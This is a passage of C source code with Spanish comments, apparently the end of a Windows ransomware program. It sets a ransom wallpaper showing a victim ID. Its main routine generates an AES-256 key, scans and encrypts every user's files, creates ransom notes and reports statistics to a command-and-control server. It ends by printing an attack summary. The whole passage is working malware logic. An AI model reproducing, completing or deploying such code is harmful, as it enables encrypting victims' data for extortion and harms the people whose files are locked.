        "$g.DrawString('ID: %s', $font, $brush, 100, 600);"
        "$bmp.Save('C:\\Windows\\Temp\\ransom_wall.bmp');"
        "\"",
        g_stats.victim_id);
    
    system(cmd);
    
    // Establecer como wallpaper
    SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, 
                         (PVOID)"C:\\Windows\\Temp\\ransom_wall.bmp", 
                         SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
}

// =====================================================================
// FUNCIÓN PRINCIPAL
// =====================================================================

int main(int argc, char *argv[]) {
    // Procesar argumentos
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--test") == 0) {
            g_dry_run = 1;
        }
        if (strcmp(argv[i], "--verbose") == 0 || strcmp(argv[i], "-v") == 0) {
            g_verbose = 1;
        }
        if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            printf("Uso: %s [opciones]\n", argv[0]);
            printf("Opciones:\n");
            printf("  --test     Modo prueba (no cifra)\n");
            printf("  -v, --verbose  Modo detallado\n");
            printf("  -h, --help     Esta ayuda\n");
            return 0;
        }
    }
    
    print_banner();
    initialize_stats();
    
    printf("[1/6] Generando clave AES-256...\n");
    generate_aes_key();
    printf("    Clave: %s\n", g_stats.aes_key_hex);
    
    printf("[2/6] Escaneando sistema...\n");
    attack_all_users();
    
    if (!g_dry_run) {
        printf("[3/6] Creando notas de rescate...\n");
        create_ransom_notes();
        
        printf("[4/6] Aplicando efectos visuales...\n");
        create_wallpaper();
        
        printf("[5/6] Enviando estadísticas al servidor...\n");
        if (send_stats_to_c2()) {
            printf("    [+] Conexión exitosa\n");
        } else {
            printf("    [-] Servidor offline\n");
        }
    }
    
    printf("[6/6] Proceso completado\n");
    print_final_stats();
    
    if (!g_dry_run) {
        system("pause");
    }
    
    return 0;
}

void print_final_stats() {
    printf("\n============================================================\n");
    printf("                 RESUMEN DEL ATAQUE - WINDOWS\n");
    printf("============================================================\n");
    printf("  Usuarios afectados:      %d\n", g_stats.users_affected);
    printf("  Directorios escaneados:  %d\n", g_stats.total_directories);
    printf("  Archivos encontrados:    %d\n", g_stats.total_files_found);
    printf("  Archivos cifrados:       %d\n", g_stats.total_files_encrypted);
    printf("  Archivos omitidos:       %d (sistema)\n", g_stats.files_skipped_system);
    printf("  Datos cifrados:          %.2f MB\n", 
           (double)g_stats.total_bytes_encrypted / (1024*1024));
    printf("  Archivos parciales:      %d (grandes >100MB)\n", g_stats.files_partially_encrypted);
    printf("  ID de víctima:           %s\n", g_stats.victim_id);
    printf("  Clave AES-256:           %s\n", g_stats.aes_key_hex);
    printf("============================================================\n");
    printf("  ⚠️  EL SISTEMA OPERATIVO SIGUE FUNCIONAL\n");
    printf("  ⚠️  LOS DATOS DE USUARIO ESTÁN CIFRADOS\n");
    printf("  ⚠️  CLAVE NECESARIA PARA RECUPERAR: %s\n", g_stats.aes_key_hex);
    printf("============================================================\n\n");
}
